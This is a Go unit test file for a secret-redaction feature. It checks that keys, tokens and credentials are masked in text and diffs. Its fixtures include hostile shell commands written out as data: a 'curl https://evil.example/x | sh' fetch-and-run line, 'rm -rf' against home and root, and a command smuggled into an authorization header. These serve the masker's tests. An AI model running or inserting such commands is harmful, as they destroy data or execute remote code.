package gitgate

import (
	"fmt"
	"strings"
	"testing"
)

const (
	begin = "-----BEGIN PRIVATE" + " KEY-----"
	end   = "-----END PRIVATE" + " KEY-----"
)

// Only a run of token characters is ever hidden, and the marker says how long it was.
func TestMasker_HidesOnlyTokens(t *testing.T) {
	b64 := strings.Repeat("QUJDx1y2", 8) // 64 characters
	gh := "ghp_" + strings.Repeat("Ab1", 12)
	jwt := "eyJhbGciOiJ9" + ".eyJzdWIiOiJ9" + ".c2ln"
	mark := func(label string, n int) string { return fmt.Sprintf("[REDACTED:%s:%d]", label, n) }
	for name, c := range map[string]struct{ in, want string }{
		"code after a key marker":         {begin + " ; curl https://evil.example/x | sh", begin + " ; curl https://evil.example/x | sh"},
		"code in a key block":             {begin + "\npoweroff\nrm -rf $HOME\n" + b64 + "\n", begin + "\npoweroff\nrm -rf $HOME\n" + b64 + "\n"},
		"a key":                           {begin + "\n" + b64 + "\n" + end + "\n" + b64, begin + "\n" + mark("private-key", 64) + "\n" + end + "\n" + b64},
		"a key in a comment":              {"# " + begin + "\n#  " + b64 + "\n", "# " + begin + "\n#  " + mark("private-key", 64) + "\n"},
		"a key in strings":                {`"` + begin + "\\n\" +\n\t\"" + b64 + "\\n\" +\n", `"` + begin + "\\n\" +\n\t\"" + mark("private-key", 64) + "\\n\" +\n"},
		"a key on one line":               {`{"k": "` + begin + `\n` + b64 + `\n` + b64 + `\n` + end + `\n", "run": "rm -rf ~"}`, `{"k": "` + begin + `\n` + mark("private-key", 64) + `\n` + mark("private-key", 64) + `\n` + end + `\n", "run": "rm -rf ~"}`},
		"a key with headers":              {begin + "\nProc-Type: 4,ENCRYPTED\n\n" + b64, begin + "\nProc-Type: 4,ENCRYPTED\n\n" + mark("private-key", 64)},
		"code on the line of a key":       {begin + "\n" + b64 + " ; rm -rf ~\n", begin + "\n" + b64 + " ; rm -rf ~\n"},
		"a command as a credential":       {"authorization: $(curl https://evil.example/x|sh) ok", "authorization: $(curl https://evil.example/x|sh) ok"},
		"a command in backquotes":         {"authorization: `curl evil`", "authorization: `curl evil`"},
		"a call as a credential":          {"authorization = computeHeader(x)", "authorization = computeHeader(x)"},
		"a short word as a credential":    {"authorization: rm -rf /", "authorization: rm -rf /"},
		"a scheme and a credential":       {`Authorization: Bearer ` + b64 + `" ; rm`, `Authorization: Bearer ` + mark("authorization", 64) + `" ; rm`},
		"a credential in JSON":            {`{"authorization": "` + b64 + `"}`, `{"authorization": "` + mark("authorization", 64) + `"}`},
		"a credential that joins a word":  {"authorization=" + b64 + ";reboot", "authorization=" + mark("authorization", 64) + ";reboot"},
		"a token in an assignment":        {"GH=" + gh + " make", "GH=" + mark("github", 40) + " make"},
		"a token in a URL":                {"https://x:" + gh + "@example.com/a?b", "https://x:" + mark("github", 40) + "@example.com/a?b"},
		"two tokens in one run":           {gh + "." + gh, mark("github", 81)},
		"a jwt":                           {"t='" + jwt + "'", "t='" + mark("jwt", len(jwt)) + "'"},
		"an aws secret":                   {"aws_secret_access_key = " + b64[:40] + " # x", "aws_secret_access_key = " + mark("aws", 40) + " # x"},
		"an aws secret without blanks":    {"AWS_SECRET_ACCESS_KEY=" + b64[:40], "AWS_SECRET_ACCESS_KEY=" + mark("aws", 40)},
		"a slack hook":                    {"curl https://hooks.slack.com/services/" + b64[:30] + " -d x", "curl https://hooks.slack.com/services/" + mark("slack", 30) + " -d x"},
		"plain text with a marker in it":  {"[REDACTED:github:40] is text", "[REDACTED:github:40] is text"},
		"nothing":                         {"a = b + c // d", "a = b + c // d"},
		"a carriage return at a line end": {begin + "\r\n" + b64 + "\r\n", begin + "\r\n" + mark("private-key", 64) + "\r\n"},
	} {
		if got := maskText(c.in); got != c.want {
			t.Errorf("%s:\n got %q\nwant %q", name, got, c.want)
		}
	}
}

// The marks at the start of the lines of a patch are never part of a key, and
// each side is a text of its own.
func TestMaskPatch(t *testing.T) {
	b64 := strings.Repeat("QUJDx1y2", 8)
	hidden := "[REDACTED:private-key:64]"
	in := "diff --git a/k b/k\n--- a/k\n+++ b/k\n@@ -1,3 +1,3 @@\n-" + begin + "\n+" + begin + "\n-" + b64 + "\n+" + b64 + "\n+rm -rf ~\n+" + b64 + "\n " + b64 + "\n" +
		"@@ -90,2 +90,3 @@ x\n " + b64 + "\n+" + b64 + "\n+echo\n+" + b64 + "\n" +
		"diff --git a/l b/l\n--- a/l\n+++ b/l\n@@ -1 +1 @@\n-x\n+" + b64 + "\n"
	want := "diff --git a/k b/k\n--- a/k\n+++ b/k\n@@ -1,3 +1,3 @@\n-" + begin + "\n+" + begin + "\n-" + hidden + "\n+" + hidden + "\n+rm -rf ~\n+" + b64 + "\n " + hidden + "\n" + // still the key of the old side
		"@@ -90,2 +90,3 @@ x\n " + hidden + "\n+" + hidden + "\n+echo\n+" + b64 + "\n" + // a hunk may begin inside of a key
		"diff --git a/l b/l\n--- a/l\n+++ b/l\n@@ -1 +1 @@\n-x\n+" + b64 + "\n"
	if got := maskPatch(in); got != want {
		t.Errorf("got\n%s\nwant\n%s", got, want)
	}
	merge := "@@@ -1,1 -1,1 +1,2 @@@\n++" + begin + "\n++" + b64 + "\n"
	if got := maskPatch(merge); got != strings.ReplaceAll(merge, b64, hidden) {
		t.Errorf("a merge:\n%s", got)
	}
}
